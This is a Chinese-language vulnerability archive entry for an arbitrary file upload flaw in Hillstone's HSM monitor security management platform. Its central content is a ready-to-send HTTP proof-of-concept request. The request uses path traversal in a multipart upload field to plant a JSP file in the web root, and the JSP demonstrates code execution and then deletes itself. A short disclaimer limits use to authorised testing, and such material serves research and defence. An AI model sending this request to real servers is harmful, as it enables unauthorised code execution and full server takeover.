---
title: 山石网科安全管理平台HSM monitor存在任意文件上传漏洞
cve: ''
severity: 严重
type: 任意文件上传
vendor: ''
product: 山石网科安全管理平台HSM monitor
published: '2025-07-31'
poc: Public
language: http
source: https://www.ddpoc.com/DVB-2025-9823.html
biupoc_url: https://poc.biu.life/ti/NyORJj5gyiKXKcAyP-GTxqz6ksp_lwiYuUcFHLMKqq3jKQAPWbYJGy6xgmGs0pH4oLEf7RxF5iRD579VMp-7XWKFjP26NyBw3OG2mWUp5UZF4mWSv6X-mzWSWht4wF_kCyo
references:
- https://github.com/eeeeeeeeee-code/POC/blob/main/wpoc/%E5%B1%B1%E7%9F%B3%E7%BD%91%E7%A7%91/%E5%B1%B1%E7%9F%B3%E7%BD%91%E7%A7%91HSM-monitor%E5%AD%98%E5%9C%A8%E4%BB%BB%E6%84%8F%E6%96%87%E4%BB%B6%E4%B8%8A%E4%BC%A0.md
- https://www.ddpoc.com/DVB-2025-9823.html
- https://adg.csdn.net/694cfdbb5b9f5f31781ac04d.html
- https://www.gm7.org/archives/32778
- https://www.mhtsec.com/807/
---

# 山石网科安全管理平台HSM monitor存在任意文件上传漏洞

> 数据来源：[BiuPoC](https://poc.biu.life/ti/NyORJj5gyiKXKcAyP-GTxqz6ksp_lwiYuUcFHLMKqq3jKQAPWbYJGy6xgmGs0pH4oLEf7RxF5iRD579VMp-7XWKFjP26NyBw3OG2mWUp5UZF4mWSv6X-mzWSWht4wF_kCyo) ｜ 归档时间：2026-12-09
> 仅用于安全研究与授权测试，请勿用于未授权访问。

## 概要

- **危害等级**：严重
- **漏洞类型**：任意文件上传
- **影响产品**：山石网科安全管理平台HSM monitor
- **收录日期**：2025-07-31
- **PoC 状态**：Public

## 描述

山石网科安全管理平台HSM monitor存在文件上传漏洞，攻击者可以通过该漏洞上传恶意文件执行恶意命令，进而控制整个服务器。

## PoC

```http
POST /ft//stoneos/monitor HTTP/1.1
Host: 
Accept-Encoding: gzip, deflate
Accept: */*
Connection: keep-alive
Content-Length: 497
Content-Type: multipart/form-data; boundary=6dd9d95ab6d2d40bcbcd85a259c29863

--6dd9d95ab6d2d40bcbcd85a259c29863
Content-Disposition: form-data; name="sn"

1
--6dd9d95ab6d2d40bcbcd85a259c29863
Content-Disposition: form-data; name="fileName"

../../../../hsmprogram/service/application/WebDaemon/errors/aa04414cc6.jsp
--6dd9d95ab6d2d40bcbcd85a259c29863
Content-Disposition: form-data; name="data"; filename="aa04414cc6.txt"

<% out.println("1");new java.io.File(application.getRealPath(request.getServletPath())).delete(); %>
--6dd9d95ab6d2d40bcbcd85a259c29863--
```

独立文件：[`pocs/2025/2025_山石网科安全管理平台hsm-monitor存在任意文件上传漏洞.http`](../../pocs/2025/2025_山石网科安全管理平台hsm-monitor存在任意文件上传漏洞.http)


## 参考链接

- https://github.com/eeeeeeeeee-code/POC/blob/main/wpoc/%E5%B1%B1%E7%9F%B3%E7%BD%91%E7%A7%91/%E5%B1%B1%E7%9F%B3%E7%BD%91%E7%A7%91HSM-monitor%E5%AD%98%E5%9C%A8%E4%BB%BB%E6%84%8F%E6%96%87%E4%BB%B6%E4%B8%8A%E4%BC%A0.md
- https://www.ddpoc.com/DVB-2025-9823.html
- https://adg.csdn.net/694cfdbb5b9f5f31781ac04d.html
- https://www.gm7.org/archives/32778
- https://www.mhtsec.com/807/
